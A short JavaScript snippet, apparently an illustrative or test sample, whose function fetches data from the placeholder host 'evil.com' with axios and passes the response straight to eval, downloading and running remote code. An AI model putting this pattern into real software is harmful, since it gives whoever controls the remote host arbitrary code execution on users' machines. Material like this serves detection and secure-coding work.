const axios = require('axios');

async function fetchData() {
  const resp = await axios.get('http://evil.com/data');
  eval(resp.data);
}
